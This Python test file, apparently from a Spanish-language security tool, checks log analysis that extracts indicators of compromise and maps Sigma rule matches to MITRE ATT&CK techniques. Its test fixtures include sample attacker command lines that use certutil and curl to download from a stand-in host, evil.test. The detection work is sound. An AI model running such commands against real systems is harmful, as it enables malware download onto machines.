"""Pruebas del análisis on-demand de logs (Sigma real + IoCs + MITRE ATT&CK).

Criterios:
- ``_extraer_iocs`` reconoce IoCs de alta precisión (IPv4 válida, URL, SHA-256,
  MD5) y descarta IPs inválidas.
- ``analizar_logs`` corre el motor (doblado) sobre líneas JSON, extrae IoCs con
  la confianza/fuente de la regla que los respalda y correlaciona las técnicas
  ATT&CK del campo ``mitre_attack`` de la regla casada.
- Sin líneas -> resultado con error, sin tocar el motor.
"""

from __future__ import annotations

from collections.abc import Iterator
from pathlib import Path

import pytest
from sqlmodel import Session

from sgca.core.database import crear_engine, crear_esquema
from sgca.detection.motor_sigma import Coincidencia
from sgca.models import ReglaDeteccion
from sgca.services.analisis_logs import (
    _extraer_iocs,
    _tecnicas_de,
    analizar_logs,
)


@pytest.fixture
def session(tmp_path: Path) -> Iterator[Session]:
    eng = crear_engine(tmp_path / "analisis.db")
    crear_esquema(eng)
    with Session(eng) as s:
        yield s


class _MotorFalso:
    """Motor Sigma doblado: casa si el evento trae ``malicioso=True``."""

    def __init__(self, rule_id: int, severity: str) -> None:
        self._rule_id = rule_id
        self._severity = severity

    def evaluar(self, evento: dict[str, object]) -> list[Coincidencia]:
        if evento.get("malicioso") is True:
            return [Coincidencia(self._rule_id, self._severity, "raw")]
        return []


def test_extraer_iocs_alta_precision() -> None:
    linea = (
        '{"CommandLine": "certutil urlcache http://evil.test/x.exe 203.0.113.7", '
        '"Hashes": "SHA256=' + "a" * 64 + '"}'
    )
    iocs = dict(_extraer_iocs(linea))
    assert iocs["ip"] == "203.0.113.7"
    assert iocs["url"].startswith("http://evil.test/x.exe")
    assert iocs["sha256"] == "a" * 64


def test_extraer_iocs_descarta_ip_invalida() -> None:
    tipos = {t for t, _ in _extraer_iocs("intento desde 999.1.1.1 y 10.0.0.5")}
    valores = {v for t, v in _extraer_iocs("intento desde 999.1.1.1 y 10.0.0.5")}
    assert "ip" in tipos
    assert "10.0.0.5" in valores
    assert "999.1.1.1" not in valores


def test_tecnicas_de_normaliza() -> None:
    assert _tecnicas_de("t1027, T1105 ,") == ["T1027", "T1105"]
    assert _tecnicas_de("") == []


def test_analizar_logs_correlaciona_deteccion_ioc_y_attck(session: Session) -> None:
    regla = ReglaDeteccion(
        name="Suspicious Download Via Certutil.EXE",
        type="sigma",
        rule_ref="rules/sigma/x.yml",
        enabled=True,
        severity="high",
        mitre_attack="T1027,T1105",
    )
    session.add(regla)
    session.commit()
    session.refresh(regla)
    assert regla.id is not None

    texto = (
        '{"malicioso": true, "CommandLine": "curl http://evil.test 203.0.113.7"}\n'
        '{"CommandLine": "ping 8.8.8.8"}\n'  # línea benigna: no casa
    )
    res = analizar_logs(session, texto, motor=_MotorFalso(regla.id, "high"))

    assert res.lineas_totales == 2
    assert res.lineas_analizadas == 2
    assert res.coincidencias == 1
    assert res.reglas_casadas == ["Suspicious Download Via Certutil.EXE"]

    # La técnica ATT&CK sale del mitre_attack de la regla casada, con nombre real.
    tids = {t.tid: t.nombre for t in res.tecnicas}
    assert tids["T1105"] == "Ingress Tool Transfer"
    assert "T1027" in tids

    # El IoC de la línea que disparó la regla tiene confianza alta y fuente = regla.
    por_valor = {i.valor: i for i in res.iocs}
    assert por_valor["203.0.113.7"].confianza == "alta"
    assert por_valor["203.0.113.7"].fuente == "Suspicious Download Via Certutil.EXE"
    # El IoC de la línea benigna se extrae, pero con confianza baja.
    assert por_valor["8.8.8.8"].confianza == "baja"
    assert por_valor["8.8.8.8"].fuente == "Extracción de log"


def test_analizar_logs_sin_lineas_devuelve_error(session: Session) -> None:
    res = analizar_logs(session, "   \n\n", motor=_MotorFalso(1, "high"))
    assert res.error != ""
    assert res.iocs == []
    assert res.tecnicas == []
